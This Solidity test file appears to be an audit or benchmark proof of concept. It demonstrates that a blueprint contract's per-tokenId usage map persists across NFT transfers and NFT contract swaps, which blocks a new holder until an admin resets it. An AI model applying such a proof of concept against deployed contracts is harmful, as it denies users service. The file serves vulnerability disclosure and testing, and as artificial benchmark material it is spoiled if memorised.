// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "./MockERC721.sol";

contract Exploit_434_L11_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    string constant PROPOSAL = "proposal";
    string constant SERVER = "server";

    function _data(bytes32 pid, uint256 tokenId) internal view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, PROPOSAL, workerAddress, SERVER, tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));

        // Bob's legitimate first use with a fresh NFT tokenId 456
        nft.mint(bob, 456);
        bytes32 bobPid1 = keccak256("bobProject1");
        vm.prank(bob);
        bool okBefore = _probe("bobCreateAgent", address(blueprint), _data(bobPid1, 456));
        assertTrue(okBefore, "Bob's initial createAgentWithNFT should succeed");

        // Alice uses NFT tokenId 123
        nft.mint(alice, 123);
        bytes32 alicePid = keccak256("aliceProject");
        vm.prank(alice);
        blueprint.createAgentWithNFT(alicePid, PROPOSAL, workerAddress, SERVER, 123);

        // Simulate transfer of NFT 123 to Bob
        nft.mint(bob, 123);

        // Attempt reinitialization (should revert, does not reset mapping)
        try blueprint.initialize() {} catch {}

        // Admin swaps NFT contract address (does not reset nftTokenIdMap)
        MockERC721 newNft = new MockERC721();
        blueprint.setNFTContractAddress(address(newNft));
        newNft.mint(bob, 123);

        // Bob tries to use the transferred NFT 123
        bytes32 bobPid2 = keccak256("bobProject2");
        vm.prank(bob);
        bool okAfter = _probe("bobCreateAgent", address(blueprint), _data(bobPid2, 123));
        assertFalse(okAfter, "Bob should be blocked from using previously used NFT tokenId");

        // Admin can reset via resetAgentCreationStatus (shows lock is not truly permanent)
        blueprint.resetAgentCreationStatus(bob, 123);
        bytes32 bobPid3 = keccak256("bobProject3");
        vm.prank(bob);
        bytes32 req = blueprint.createAgentWithNFT(bobPid3, PROPOSAL, workerAddress, SERVER, 123);
        assertTrue(req != bytes32(0), "Admin reset should unlock tokenId");
    }
}
